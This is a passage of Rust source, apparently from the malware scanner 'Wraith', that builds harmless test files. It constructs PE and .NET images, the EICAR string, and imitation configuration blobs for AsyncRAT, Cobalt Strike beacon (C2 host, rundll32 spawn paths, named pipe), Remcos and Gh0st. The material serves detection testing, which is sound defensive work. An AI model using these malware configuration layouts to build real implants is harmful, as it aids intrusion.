//! Synthetic, harmless test artifacts.
//!
//! Wraith ships a small generator that builds files which *look* like known
//! RATs (strings, encrypted configuration blocks, suspicious API imports)
//! without containing any real malicious code. They are used by the unit
//! tests, by `wraith selftest`, and to demonstrate the real-time sensor.

use crate::core::crypto;
use crate::core::strings::base64_encode;
use crate::scan::pe::{IMAGE_FILE_DLL, IMAGE_FILE_EXECUTABLE_IMAGE};
use std::collections::HashMap;
use std::path::{Path, PathBuf};

// ---------------------------------------------------------------------------
// PE builder
// ---------------------------------------------------------------------------

fn align(v: u32, a: u32) -> u32 {
    if a == 0 {
        v
    } else {
        (v + a - 1) & !(a - 1)
    }
}

fn put_u16(v: &mut [u8], o: usize, x: u16) {
    let b = x.to_le_bytes();
    v[o] = b[0];
    v[o + 1] = b[1];
}

fn put_u32(v: &mut [u8], o: usize, x: u32) {
    let b = x.to_le_bytes();
    v[o..o + 4].copy_from_slice(&b);
}

fn put_u64(v: &mut [u8], o: usize, x: u64) {
    let b = x.to_le_bytes();
    v[o..o + 8].copy_from_slice(&b);
}

/// CLR (`.NET`) header description for the PE builder.
#[derive(Debug, Clone, Default)]
pub struct ClrSpec {
    pub metadata: Vec<u8>,
    pub flags: u32,
    pub entry_token: u32,
    /// `(name, bytes)` of embedded managed resources.
    pub managed_resources: Vec<(String, Vec<u8>)>,
}

struct Sec {
    name: String,
    characteristics: u32,
    data: Vec<u8>,
    vaddr: u32,
    raw_offset: u32,
    raw_size: u32,
}

fn sec_index(secs: &[Sec], name: &str) -> Option<usize> {
    secs.iter().position(|s| s.name == name)
}

fn push_sec(secs: &mut Vec<Sec>, name: &str, characteristics: u32, data: Vec<u8>) {
    secs.push(Sec {
        name: name.to_string(),
        characteristics,
        data,
        vaddr: 0,
        raw_offset: 0,
        raw_size: 0,
    });
}

fn managed_blob(resources: &[(String, Vec<u8>)]) -> Vec<u8> {
    let mut blob = Vec::new();
    for (_, data) in resources {
        blob.extend_from_slice(&(data.len() as u32).to_le_bytes());
        blob.extend_from_slice(data);
        while blob.len() % 4 != 0 {
            blob.push(0);
        }
    }
    blob
}

/// Builds minimal but valid PE images for tests and demonstrations.
#[derive(Debug, Clone)]
pub struct PeBuilder {
    pub is_pe32_plus: bool,
    pub machine: u16,
    pub timestamp: u32,
    pub characteristics: u16,
    pub dll_characteristics: u16,
    pub subsystem: u16,
    pub image_base: u64,
    pub section_alignment: u32,
    pub file_alignment: u32,
    pub sections: Vec<(String, u32, Vec<u8>)>,
    pub imports: Vec<(String, Vec<String>)>,
    pub resources: Vec<(u16, String, Vec<u8>)>,
    pub clr: Option<ClrSpec>,
    pub debug_pdb: Option<String>,
    pub tls_callbacks: usize,
    pub signature: Option<Vec<u8>>,
}

impl Default for PeBuilder {
    fn default() -> Self {
        PeBuilder {
            is_pe32_plus: true,
            machine: 0x8664,
            timestamp: 0x6000_0000,
            characteristics: IMAGE_FILE_EXECUTABLE_IMAGE | 0x0020,
            dll_characteristics: 0x0020 | 0x0040 | 0x0100 | 0x4000,
            subsystem: 2,
            image_base: 0x0000_0001_4000_0000,
            section_alignment: 0x1000,
            file_alignment: 0x200,
            sections: Vec::new(),
            imports: Vec::new(),
            resources: Vec::new(),
            clr: None,
            debug_pdb: None,
            tls_callbacks: 0,
            signature: None,
        }
    }
}

impl PeBuilder {
    pub fn new() -> Self {
        Self::default()
    }

    pub fn section(mut self, name: &str, characteristics: u32, data: Vec<u8>) -> Self {
        self.sections.push((name.to_string(), characteristics, data));
        self
    }

    pub fn import(mut self, dll: &str, funcs: &[&str]) -> Self {
        self.imports.push((dll.to_string(), funcs.iter().map(|s| s.to_string()).collect()));
        self
    }

    pub fn resource(mut self, type_id: u16, name: &str, data: Vec<u8>) -> Self {
        self.resources.push((type_id, name.to_string(), data));
        self
    }

    pub fn clr(mut self, metadata: Vec<u8>, flags: u32, managed_resources: Vec<(String, Vec<u8>)>) -> Self {
        self.clr = Some(ClrSpec { metadata, flags, entry_token: 0x0600_0001, managed_resources });
        self
    }

    pub fn timestamp(mut self, ts: u32) -> Self {
        self.timestamp = ts;
        self
    }

    pub fn dll(mut self, is_dll: bool) -> Self {
        if is_dll {
            self.characteristics |= IMAGE_FILE_DLL;
        } else {
            self.characteristics &= !IMAGE_FILE_DLL;
        }
        self
    }

    pub fn machine(mut self, m: u16) -> Self {
        self.machine = m;
        self
    }

    pub fn subsystem(mut self, s: u16) -> Self {
        self.subsystem = s;
        self
    }

    pub fn pe32(mut self) -> Self {
        self.is_pe32_plus = false;
        self.machine = 0x14c;
        self.image_base = 0x0040_0000;
        self.characteristics |= 0x0100;
        self
    }

    pub fn signature(mut self, blob: Vec<u8>) -> Self {
        self.signature = Some(blob);
        self
    }

    pub fn tls_callbacks(mut self, n: usize) -> Self {
        self.tls_callbacks = n;
        self
    }

    pub fn pdb(mut self, path: &str) -> Self {
        self.debug_pdb = Some(path.to_string());
        self
    }

    fn build_idata(&self, base: u32) -> Vec<u8> {
        let n = self.imports.len();
        let ptr = if self.is_pe32_plus { 8 } else { 4 };
        let mut off = (n + 1) * 20;
        let mut thunk_off = Vec::new();
        let mut iat_off = Vec::new();
        for (_, funcs) in &self.imports {
            thunk_off.push(off);
            off += (funcs.len() + 1) * ptr;
        }
        for (_, funcs) in &self.imports {
            iat_off.push(off);
            off += (funcs.len() + 1) * ptr;
        }
        let mut hint_off: Vec<Option<usize>> = Vec::new();
        for (_, funcs) in &self.imports {
            for f in funcs {
                if f.starts_with("ord") && f.len() > 3 && f[3..].chars().all(|c| c.is_ascii_digit()) {
                    hint_off.push(None);
                } else {
                    hint_off.push(Some(off));
                    off += (2 + f.len() + 1 + 1) & !1;
                }
            }
        }
        let mut name_off = Vec::new();
        for (dll, _) in &self.imports {
            name_off.push(off);
            off += dll.len() + 1;
        }
        let mut out = vec![0u8; off];
        for i in 0..n {
            let o = i * 20;
            put_u32(&mut out, o, base + thunk_off[i] as u32);
            put_u32(&mut out, o + 12, base + name_off[i] as u32);
            put_u32(&mut out, o + 16, base + iat_off[i] as u32);
        }
        let high: u64 = if self.is_pe32_plus { 1 << 63 } else { 1 << 31 };
        let mut hi = 0usize;
        for (i, (_, funcs)) in self.imports.iter().enumerate() {
            for (j, f) in funcs.iter().enumerate() {
                let val = match hint_off[hi] {
                    Some(o) => (base + o as u32) as u64,
                    None => high | f[3..].parse::<u64>().unwrap_or(0),
                };
                for arr in [thunk_off[i], iat_off[i]] {
                    let o = arr + j * ptr;
                    if self.is_pe32_plus {
                        put_u64(&mut out, o, val);
                    } else {
                        put_u32(&mut out, o, val as u32);
                    }
                }
                if let Some(o) = hint_off[hi] {
                    out[o + 2..o + 2 + f.len()].copy_from_slice(f.as_bytes());
                }
                hi += 1;
            }
        }
        for (i, (dll, _)) in self.imports.iter().enumerate() {
            out[name_off[i]..name_off[i] + dll.len()].copy_from_slice(dll.as_bytes());
        }
        out
    }

    fn build_rsrc(&self, base: u32) -> Vec<u8> {
        let n = self.resources.len();
        let mut nd = Vec::new();
        let mut ld = Vec::new();
        let mut de = Vec::new();
        let mut data_off = Vec::new();
        let mut off = 16 + 8 * n;
        for i in 0..n {
            nd.push(off);
            off += 24;
            ld.push(off);
            off += 24;
            de.push(off);
            off += 16;
            let start = align(off as u32, 4) as usize;
            data_off.push(start);
            off = start + self.resources[i].2.len();
        }
        let mut str_off = Vec::new();
        for (_, name, _) in &self.resources {
            str_off.push(off);
            off += 2 + name.encode_utf16().count() * 2;
        }
        let mut out = vec![0u8; off];
        // Type directory.
        put_u16(&mut out, 4, 4);
        put_u16(&mut out, 12, 0);
        put_u16(&mut out, 14, n as u16);
        for i in 0..n {
            let e = 16 + i * 8;
            put_u32(&mut out, e, self.resources[i].0 as u32);
            put_u32(&mut out, e + 4, 0x8000_0000 | nd[i] as u32);
            // Name directory.
            let o = nd[i];
            put_u16(&mut out, o + 4, 4);
            put_u16(&mut out, o + 12, 1);
            put_u16(&mut out, o + 14, 0);
            put_u32(&mut out, o + 16, 0x8000_0000 | str_off[i] as u32);
            put_u32(&mut out, o + 20, 0x8000_0000 | ld[i] as u32);
            // Language directory.
            let o = ld[i];
            put_u16(&mut out, o + 4, 4);
            put_u16(&mut out, o + 12, 0);
            put_u16(&mut out, o + 14, 1);
            put_u32(&mut out, o + 16, 0x409);
            put_u32(&mut out, o + 20, de[i] as u32);
            // Data entry.
            let o = de[i];
            put_u32(&mut out, o, base + data_off[i] as u32);
            put_u32(&mut out, o + 4, self.resources[i].2.len() as u32);
            // Name string.
            let units: Vec<u16> = self.resources[i].1.encode_utf16().collect();
            let o = str_off[i];
            put_u16(&mut out, o, units.len() as u16);
            for (k, u) in units.iter().enumerate() {
                put_u16(&mut out, o + 2 + k * 2, *u);
            }
            // Payload.
            let s = data_off[i];
            out[s..s + self.resources[i].2.len()].copy_from_slice(&self.resources[i].2);
        }
        out
    }

    /// Offsets of managed resources inside the CLR resource blob.
    pub fn managed_resource_offsets(resources: &[(String, Vec<u8>)]) -> Vec<u32> {
        let mut out = Vec::new();
        let mut off = 0u32;
        for (_, data) in resources {
            out.push(off);
            off += align(4 + data.len() as u32, 4);
        }
        out
    }

    /// Serialise the image.
    pub fn build(&self) -> Vec<u8> {
        let mut secs: Vec<Sec> = Vec::new();
        if !self.sections.iter().any(|(n, _, _)| n == ".text") {
            let mut code = vec![0x48, 0x31, 0xC0, 0xC3];
            code.resize(0x200, 0xCC);
            push_sec(&mut secs, ".text", 0x6000_0020, code);
        }
        for (n, c, d) in &self.sections {
            push_sec(&mut secs, n, *c, d.clone());
        }
        // Sections whose contents depend on addresses are created with the
        // exact final size so that the first layout pass is final.
        if !self.imports.is_empty() {
            let data = self.build_idata(0);
            push_sec(&mut secs, ".idata", 0xC000_0040, data);
        }
        if !self.resources.is_empty() {
            let data = self.build_rsrc(0);
            push_sec(&mut secs, ".rsrc", 0x4000_0040, data);
        }
        if let Some(spec) = &self.clr {
            push_sec(&mut secs, ".cormeta", 0x4000_0040, vec![0u8; 72 + spec.metadata.len()]);
            push_sec(&mut secs, ".mres", 0x4000_0040, managed_blob(&spec.managed_resources));
        }
        if let Some(pdb) = &self.debug_pdb {
            push_sec(&mut secs, ".debug", 0x4000_0040, vec![0u8; 28 + 4 + 16 + 4 + pdb.len() + 1]);
        }
        if self.tls_callbacks > 0 {
            let ptr = if self.is_pe32_plus { 8 } else { 4 };
            push_sec(&mut secs, ".tls", 0xC000_0040, vec![0u8; 40 + (self.tls_callbacks + 1) * ptr]);
        }
        push_sec(&mut secs, ".reloc", 0x4200_0040, vec![0u8; 12]);

        // Layout pass.
        let opt_size: u32 = if self.is_pe32_plus { 240 } else { 224 };
        let headers_size = align(0x98 + opt_size + 40 * secs.len() as u32, self.file_alignment);
        let mut vaddr = self.section_alignment;
        let mut raw = headers_size;
        for s in secs.iter_mut() {
            s.vaddr = vaddr;
            s.raw_offset = raw;
            s.raw_size = align(s.data.len() as u32, self.file_alignment).max(self.file_alignment);
            vaddr = align(vaddr + s.data.len().max(1) as u32, self.section_alignment);
            raw += s.raw_size;
        }
        let text_idx = sec_index(&secs, ".text").unwrap_or(0);
        let entry_rva = secs[text_idx].vaddr;

        // Contents that need addresses.
        let mut dirs = [(0u32, 0u32); 16];
        if let Some(i) = sec_index(&secs, ".idata") {
            let base = secs[i].vaddr;
            secs[i].data = self.build_idata(base);
            dirs[1] = (base, secs[i].data.len() as u32);
        }
        if let Some(i) = sec_index(&secs, ".rsrc") {
            let base = secs[i].vaddr;
            secs[i].data = self.build_rsrc(base);
            dirs[2] = (base, secs[i].data.len() as u32);
        }
        if let Some(spec) = &self.clr {
            let meta_idx = sec_index(&secs, ".cormeta").unwrap();
            let res_idx = sec_index(&secs, ".mres").unwrap();
            let meta_base = secs[meta_idx].vaddr;
            let res_base = secs[res_idx].vaddr;
            let res_len = secs[res_idx].data.len() as u32;
            let mut hdr = vec![0u8; 72];
            put_u32(&mut hdr, 0, 72);
            put_u16(&mut hdr, 4, 2);
            put_u16(&mut hdr, 6, 5);
            put_u32(&mut hdr, 8, meta_base + 72);
            put_u32(&mut hdr, 12, spec.metadata.len() as u32);
            put_u32(&mut hdr, 16, spec.flags);
            put_u32(&mut hdr, 20, spec.entry_token);
            put_u32(&mut hdr, 24, res_base);
            put_u32(&mut hdr, 28, res_len);
            secs[meta_idx].data = hdr;
            secs[meta_idx].data.extend_from_slice(&spec.metadata);
            dirs[14] = (meta_base, 72);
        }
        if let Some(pdb) = &self.debug_pdb {
            let i = sec_index(&secs, ".debug").unwrap();
            let base = secs[i].vaddr;
            let raw_off = secs[i].raw_offset;
            let path = pdb.as_bytes();
            let mut data = vec![0u8; 28];
            put_u32(&mut data, 4, self.timestamp);
            put_u32(&mut data, 12, 2);
            put_u32(&mut data, 16, (24 + path.len() + 1) as u32);
            put_u32(&mut data, 20, base + 28);
            put_u32(&mut data, 24, raw_off + 28);
            data.extend_from_slice(b"RSDS");
            data.extend_from_slice(&[0xAB; 16]);
            data.extend_from_slice(&1u32.to_le_bytes());
            data.extend_from_slice(path);
            data.push(0);
            secs[i].data = data;
            dirs[6] = (base, 28);
        }
        if self.tls_callbacks > 0 {
            let i = sec_index(&secs, ".tls").unwrap();
            let base = secs[i].vaddr;
            let ptr = if self.is_pe32_plus { 8 } else { 4 };
            let mut data = vec![0u8; 40 + (self.tls_callbacks + 1) * ptr];
            let (start, end, index, callbacks) = (base, base + 8, base + 16, base + 40);
            let target = base + 40 + (self.tls_callbacks as u32 + 1) * ptr as u32;
            if self.is_pe32_plus {
                put_u64(&mut data, 0, self.image_base + start as u64);
                put_u64(&mut data, 8, self.image_base + end as u64);
                put_u64(&mut data, 16, self.image_base + index as u64);
                put_u64(&mut data, 24, self.image_base + callbacks as u64);
                for k in 0..self.tls_callbacks {
                    put_u64(&mut data, 40 + k * 8, self.image_base + target as u64);
                }
            } else {
                put_u32(&mut data, 0, self.image_base as u32 + start);
                put_u32(&mut data, 4, self.image_base as u32 + end);
                put_u32(&mut data, 8, self.image_base as u32 + index);
                put_u32(&mut data, 12, self.image_base as u32 + callbacks);
                for k in 0..self.tls_callbacks {
                    put_u32(&mut data, 40 + k * 4, self.image_base as u32 + target);
                }
            }
            secs[i].data = data;
            dirs[9] = (base, 40);
        }
        if let Some(i) = sec_index(&secs, ".reloc") {
            let base = secs[i].vaddr;
            put_u32(&mut secs[i].data, 0, 0x1000);
            put_u32(&mut secs[i].data, 4, 12);
            dirs[5] = (base, 12);
        }

        // Headers.
        let mut out = vec![0u8; headers_size as usize];
        out[0] = b'M';
        out[1] = b'Z';
        put_u32(&mut out, 0x3c, 0x80);
        let stub = b"\x0e\x1f\xba\x0e\x00\xb4\x09\xcd\x21\xb8\x01\x4c\xcd\x21This program cannot be run in DOS mode.\r\r\n$";
        out[0x40..0x40 + stub.len()].copy_from_slice(stub);
        out[0x80..0x84].copy_from_slice(b"PE\0\0");
        let coff = 0x84;
        put_u16(&mut out, coff, self.machine);
        put_u16(&mut out, coff + 2, secs.len() as u16);
        put_u32(&mut out, coff + 4, self.timestamp);
        put_u16(&mut out, coff + 16, opt_size as u16);
        put_u16(&mut out, coff + 18, self.characteristics);
        let opt = 0x98;
        put_u16(&mut out, opt, if self.is_pe32_plus { 0x20b } else { 0x10b });
        out[opt + 2] = 14;
        out[opt + 3] = 0;
        put_u32(&mut out, opt + 4, secs[text_idx].raw_size);
        put_u32(&mut out, opt + 16, entry_rva);
        put_u32(&mut out, opt + 20, secs[text_idx].vaddr);
        if self.is_pe32_plus {
            put_u64(&mut out, opt + 24, self.image_base);
        } else {
            put_u32(&mut out, opt + 28, self.image_base as u32);
        }
        put_u32(&mut out, opt + 32, self.section_alignment);
        put_u32(&mut out, opt + 36, self.file_alignment);
        put_u16(&mut out, opt + 40, 6);
        put_u16(&mut out, opt + 48, 6);
        put_u32(&mut out, opt + 56, vaddr);
        put_u32(&mut out, opt + 60, headers_size);
        put_u32(&mut out, opt + 64, 0);
        put_u16(&mut out, opt + 68, self.subsystem);
        put_u16(&mut out, opt + 70, self.dll_characteristics);
        let dd = opt + if self.is_pe32_plus { 112 } else { 96 };
        put_u32(&mut out, dd - 4, 16);
        for (i, (rva, size)) in dirs.iter().enumerate() {
            put_u32(&mut out, dd + i * 8, *rva);
            put_u32(&mut out, dd + i * 8 + 4, *size);
        }
        let sec_table = opt + opt_size as usize;
        for (i, s) in secs.iter().enumerate() {
            let o = sec_table + i * 40;
            let name = s.name.as_bytes();
            let n = name.len().min(8);
            out[o..o + n].copy_from_slice(&name[..n]);
            put_u32(&mut out, o + 8, s.data.len() as u32);
            put_u32(&mut out, o + 12, s.vaddr);
            put_u32(&mut out, o + 16, s.raw_size);
            put_u32(&mut out, o + 20, s.raw_offset);
            put_u32(&mut out, o + 36, s.characteristics);
        }

        // Section data.
        for s in &secs {
            let start = s.raw_offset as usize;
            let padded = start + s.raw_size as usize;
            if padded > out.len() {
                out.resize(padded, 0);
            }
            out[start..start + s.data.len()].copy_from_slice(&s.data);
        }

        // Authenticode certificate table at the very end of the file.
        if let Some(sig) = &self.signature {
            while out.len() % 8 != 0 {
                out.push(0);
            }
            let off = out.len();
            let len = 8 + sig.len();
            out.extend_from_slice(&(len as u32).to_le_bytes());
            out.extend_from_slice(&0x0200u16.to_le_bytes());
            out.extend_from_slice(&2u16.to_le_bytes());
            out.extend_from_slice(sig);
            while out.len() % 8 != 0 {
                out.push(0);
            }
            let dd = opt + if self.is_pe32_plus { 112 } else { 96 };
            put_u32(&mut out, dd + 4 * 8, off as u32);
            put_u32(&mut out, dd + 4 * 8 + 4, len as u32);
        }
        out
    }
}

// ---------------------------------------------------------------------------
// .NET metadata builder
// ---------------------------------------------------------------------------

fn compressed_len(len: usize) -> Vec<u8> {
    if len < 0x80 {
        vec![len as u8]
    } else if len < 0x4000 {
        vec![0x80 | (len >> 8) as u8, (len & 0xff) as u8]
    } else {
        vec![0xC0 | (len >> 24) as u8, (len >> 16) as u8, (len >> 8) as u8, (len & 0xff) as u8]
    }
}

struct Heap {
    data: Vec<u8>,
    map: HashMap<Vec<u8>, u32>,
}

impl Heap {
    fn new() -> Self {
        Heap { data: vec![0], map: HashMap::new() }
    }
    /// Add a NUL-terminated entry (`#Strings`).
    fn add(&mut self, item: &[u8]) -> u32 {
        self.insert(item, true)
    }

    /// Add a length-prefixed entry without a terminator (`#Blob`).
    fn add_blob(&mut self, item: &[u8]) -> u32 {
        self.insert(item, false)
    }

    fn insert(&mut self, item: &[u8], terminate: bool) -> u32 {
        if item.is_empty() {
            return 0;
        }
        if let Some(i) = self.map.get(item) {
            return *i;
        }
        let idx = self.data.len() as u32;
        self.data.extend_from_slice(item);
        if terminate {
            self.data.push(0);
        }
        self.map.insert(item.to_vec(), idx);
        idx
    }
}

/// Builds ECMA-335 metadata for synthetic .NET test binaries.
#[derive(Default)]
pub struct MetadataBuilder {
    pub module_name: String,
    pub assembly_name: Option<String>,
    pub assembly_refs: Vec<String>,
    pub type_refs: Vec<(String, String)>,
    pub type_defs: Vec<(String, String)>,
    pub methods: Vec<String>,
    pub member_refs: Vec<String>,
    pub manifest_resources: Vec<(String, u32)>,
    pub user_strings: Vec<String>,
    pub blob_items: Vec<Vec<u8>>,
}

impl MetadataBuilder {
    pub fn new() -> Self {
        MetadataBuilder { module_name: "TestModule.dll".into(), ..Default::default() }
    }

    pub fn build(&self) -> Vec<u8> {
        let mut strings = Heap::new();
        let mut blob = Heap::new();
        let mut us: Vec<u8> = vec![0];
        let guid: Vec<u8> = vec![0x11; 16];

        let mut tables: std::collections::BTreeMap<u8, Vec<Vec<u8>>> = std::collections::BTreeMap::new();
        let module_name = strings.add(self.module_name.as_bytes());
        let mut row = Vec::new();
        row.extend_from_slice(&0u16.to_le_bytes());
        row.extend_from_slice(&(module_name as u16).to_le_bytes());
        row.extend_from_slice(&1u16.to_le_bytes()); // Mvid -> GUID #1
        row.extend_from_slice(&0u16.to_le_bytes());
        row.extend_from_slice(&0u16.to_le_bytes());
        tables.insert(0x00, vec![row]);

        for (ns, name) in &self.type_refs {
            let mut row = Vec::new();
            row.extend_from_slice(&0u16.to_le_bytes()); // ResolutionScope: nil
            row.extend_from_slice(&(strings.add(name.as_bytes()) as u16).to_le_bytes());
            row.extend_from_slice(&(strings.add(ns.as_bytes()) as u16).to_le_bytes());
            tables.entry(0x01).or_default().push(row);
        }

        let n_methods = self.methods.len();
        for (i, (ns, name)) in self.type_defs.iter().enumerate() {
            let mut row = Vec::new();
            row.extend_from_slice(&0x0010_0001u32.to_le_bytes());
            row.extend_from_slice(&(strings.add(name.as_bytes()) as u16).to_le_bytes());
            row.extend_from_slice(&(strings.add(ns.as_bytes()) as u16).to_le_bytes());
            row.extend_from_slice(&0u16.to_le_bytes()); // Extends: nil
            row.extend_from_slice(&1u16.to_le_bytes()); // FieldList
            let method_list = if i == 0 { 1 } else { 1 + n_methods as u16 };
            row.extend_from_slice(&method_list.to_le_bytes());
            tables.entry(0x02).or_default().push(row);
        }

        for m in &self.methods {
            let mut row = Vec::new();
            row.extend_from_slice(&0x0000_2050u32.to_le_bytes()); // RVA
            row.extend_from_slice(&0u16.to_le_bytes());
            row.extend_from_slice(&0x0096u16.to_le_bytes());
            row.extend_from_slice(&(strings.add(m.as_bytes()) as u16).to_le_bytes());
            let sig = blob.add_blob(&[0x04, 0x00, 0x01, 0x00, 0x01]);
            row.extend_from_slice(&(sig as u16).to_le_bytes());
            row.extend_from_slice(&1u16.to_le_bytes()); // ParamList
            tables.entry(0x06).or_default().push(row);
        }

        for m in &self.member_refs {
            let mut row = Vec::new();
            row.extend_from_slice(&0u16.to_le_bytes()); // MemberRefParent: nil
            row.extend_from_slice(&(strings.add(m.as_bytes()) as u16).to_le_bytes());
            let sig = blob.add_blob(&[0x05, 0x00, 0x01, 0x01, 0x1D, 0x0E]);
            row.extend_from_slice(&(sig as u16).to_le_bytes());
            tables.entry(0x0A).or_default().push(row);
        }

        if let Some(a) = &self.assembly_name {
            let mut row = Vec::new();
            row.extend_from_slice(&0x0000_8004u32.to_le_bytes());
            row.extend_from_slice(&1u16.to_le_bytes());
            row.extend_from_slice(&0u16.to_le_bytes());
            row.extend_from_slice(&0u16.to_le_bytes());
            row.extend_from_slice(&0u16.to_le_bytes());
            row.extend_from_slice(&0u32.to_le_bytes());
            row.extend_from_slice(&0u16.to_le_bytes()); // PublicKey
            row.extend_from_slice(&(strings.add(a.as_bytes()) as u16).to_le_bytes());
            row.extend_from_slice(&0u16.to_le_bytes()); // Culture
            tables.insert(0x20, vec![row]);
        }

        for a in &self.assembly_refs {
            let mut row = Vec::new();
            row.extend_from_slice(&4u16.to_le_bytes());
            row.extend_from_slice(&0u16.to_le_bytes());
            row.extend_from_slice(&0u16.to_le_bytes());
            row.extend_from_slice(&0u16.to_le_bytes());
            row.extend_from_slice(&0u32.to_le_bytes());
            row.extend_from_slice(&0u16.to_le_bytes()); // PublicKeyOrToken
            row.extend_from_slice(&(strings.add(a.as_bytes()) as u16).to_le_bytes());
            row.extend_from_slice(&0u16.to_le_bytes()); // Culture
            row.extend_from_slice(&0u16.to_le_bytes()); // HashValue
            tables.entry(0x23).or_default().push(row);
        }

        for (name, offset) in &self.manifest_resources {
            let mut row = Vec::new();
            row.extend_from_slice(&offset.to_le_bytes());
            row.extend_from_slice(&1u32.to_le_bytes()); // Public
            row.extend_from_slice(&(strings.add(name.as_bytes()) as u16).to_le_bytes());
            row.extend_from_slice(&0u16.to_le_bytes()); // Implementation: embedded
            tables.entry(0x28).or_default().push(row);
        }

        for item in &self.blob_items {
            let mut entry = compressed_len(item.len());
            entry.extend_from_slice(item);
            blob.add_blob(&entry);
        }
        for s in &self.user_strings {
            let units: Vec<u16> = s.encode_utf16().collect();
            let mut bytes = Vec::with_capacity(units.len() * 2 + 1);
            for u in units {
                bytes.extend_from_slice(&u.to_le_bytes());
            }
            bytes.push(0);
            us.extend_from_slice(&compressed_len(bytes.len()));
            us.extend_from_slice(&bytes);
        }

        // Tables stream.
        let mut valid: u64 = 0;
        for &t in tables.keys() {
            valid |= 1u64 << t;
        }
        let mut tstream: Vec<u8> = Vec::new();
        tstream.extend_from_slice(&0u32.to_le_bytes());
        tstream.push(2);
        tstream.push(1);
        tstream.push(0); // heap sizes: all 2-byte indexes
        tstream.push(1);
        tstream.extend_from_slice(&valid.to_le_bytes());
        tstream.extend_from_slice(&0u64.to_le_bytes());
        for rows in tables.values() {
            tstream.extend_from_slice(&(rows.len() as u32).to_le_bytes());
        }
        for rows in tables.values() {
            for r in rows {
                tstream.extend_from_slice(r);
            }
        }

        // Root.
        let version = b"v4.0.30319\0\0";
        let mut root: Vec<u8> = Vec::new();
        root.extend_from_slice(b"BSJB");
        root.extend_from_slice(&1u16.to_le_bytes());
        root.extend_from_slice(&1u16.to_le_bytes());
        root.extend_from_slice(&0u32.to_le_bytes());
        root.extend_from_slice(&(version.len() as u32).to_le_bytes());
        root.extend_from_slice(version);
        root.extend_from_slice(&0u16.to_le_bytes());
        let streams: Vec<(&str, &[u8])> = vec![
            ("#~", &tstream),
            ("#Strings", &strings.data),
            ("#US", &us),
            ("#Blob", &blob.data),
            ("#GUID", &guid),
        ];
        root.extend_from_slice(&(streams.len() as u16).to_le_bytes());
        // Stream headers are 8 bytes plus the NUL-terminated name, padded to
        // a 4-byte boundary, so their total size depends on the names.
        let names: Vec<Vec<u8>> = streams
            .iter()
            .map(|(name, _)| {
                let mut n = name.as_bytes().to_vec();
                n.push(0);
                while n.len() % 4 != 0 {
                    n.push(0);
                }
                n
            })
            .collect();
        let header_len: usize = root.len() + names.iter().map(|n| 8 + n.len()).sum::<usize>();
        let mut offset = header_len;
        let mut headers = Vec::new();
        for ((_, data), name) in streams.iter().zip(names.iter()) {
            let mut h = Vec::new();
            h.extend_from_slice(&(offset as u32).to_le_bytes());
            h.extend_from_slice(&(data.len() as u32).to_le_bytes());
            h.extend_from_slice(name);
            headers.push(h);
            offset += (data.len() + 3) & !3;
        }
        for h in headers {
            root.extend_from_slice(&h);
        }
        for (_, data) in &streams {
            root.extend_from_slice(data);
            while root.len() % 4 != 0 {
                root.push(0);
            }
        }
        root
    }
}

// ---------------------------------------------------------------------------
// Encrypted configuration blobs
// ---------------------------------------------------------------------------

/// The EICAR anti-malware test string (harmless by design).
pub fn eicar() -> Vec<u8> {
    b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*".to_vec()
}

/// AsyncRAT/Quasar style configuration: `salt | iv | AES-256-CBC(PBKDF2-SHA1)`.
pub fn asyncrat_config_blob(password: &str, plaintext: &str) -> Vec<u8> {
    let salt = [0x11u8; 16];
    let iv = [0x22u8; 16];
    let key = crypto::pbkdf2_hmac_sha1(password.as_bytes(), &salt, 50_000, 32);
    let ct = crypto::aes_cbc_encrypt(&key, &iv, &crypto::pkcs7_pad(plaintext.as_bytes())).expect("aes");
    let mut blob = salt.to_vec();
    blob.extend_from_slice(&iv);
    blob.extend_from_slice(&ct);
    blob
}

fn put_short(v: &mut Vec<u8>, t: u16, val: u16) {
    v.extend_from_slice(&t.to_le_bytes());
    v.extend_from_slice(&2u16.to_le_bytes());
    v.extend_from_slice(&val.to_le_bytes());
}

fn put_int(v: &mut Vec<u8>, t: u16, val: u32) {
    v.extend_from_slice(&t.to_le_bytes());
    v.extend_from_slice(&4u16.to_le_bytes());
    v.extend_from_slice(&val.to_le_bytes());
}

fn put_str(v: &mut Vec<u8>, t: u16, s: &str) {
    v.extend_from_slice(&t.to_le_bytes());
    v.extend_from_slice(&((s.len() + 1) as u16).to_le_bytes());
    v.extend_from_slice(s.as_bytes());
    v.push(0);
}

/// A Cobalt Strike style beacon configuration, XOR encoded with `key`.
pub fn cobalt_strike_config(c2: &str, port: u16, sleep_ms: u32, watermark: u32, key: u8) -> Vec<u8> {
    let mut tlv = Vec::new();
    put_short(&mut tlv, 1, 1);
    put_short(&mut tlv, 2, port);
    put_int(&mut tlv, 3, sleep_ms);
    put_short(&mut tlv, 5, 0);
    put_str(&mut tlv, 8, c2);
    put_str(&mut tlv, 9, "Mozilla/5.0 (Windows NT 10.0; Win64; x64)");
    put_str(&mut tlv, 10, "/submit.php");
    put_short(&mut tlv, 13, 1);
    put_str(&mut tlv, 14, "%windir%\\syswow64\\rundll32.exe");
    put_str(&mut tlv, 15, "%windir%\\sysnative\\rundll32.exe");
    put_int(&mut tlv, 36, watermark);
    put_short(&mut tlv, 37, 1);
    put_short(&mut tlv, 38, 0);
    put_int(&mut tlv, 39, 0);
    put_str(&mut tlv, 50, "\\\\.\\pipe\\msagent_abc");
    tlv.iter().map(|b| b ^ key).collect()
}

/// A Remcos style configuration: length-prefixed strings under RC4.
pub fn remcos_config_blob(key: &[u8], fields: &[&str]) -> Vec<u8> {
    let mut plain = Vec::new();
    for f in fields {
        plain.push(f.len() as u8);
        plain.extend_from_slice(f.as_bytes());
    }
    crypto::rc4(key, &plain)
}

/// A Gh0st style header: five byte tag, host, port.
pub fn gh0st_header(tag: &str, host: &str, port: u32) -> Vec<u8> {
    let mut v = tag.as_bytes()[..5].to_vec();
    v.extend_from_slice(host.as_bytes());
    v.extend_from_slice(&port.to_le_bytes());
    v.extend_from_slice(b"\x00\x00\x00\x00");
    v
}

// ---------------------------------------------------------------------------
// Sample set
// ---------------------------------------------------------------------------

/// What a generated sample is expected to trigger.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Expect {
    Malicious,
    Suspicious,
    Clean,
}

/// One generated artifact.
#[derive(Debug, Clone)]
pub struct Sample {
    pub path: PathBuf,
    pub expect: Expect,
    pub family: Option<&'static str>,
    pub description: &'static str,
}

const RW: u32 = 0xC000_0040;

/// Extract the metadata blob of a managed image.
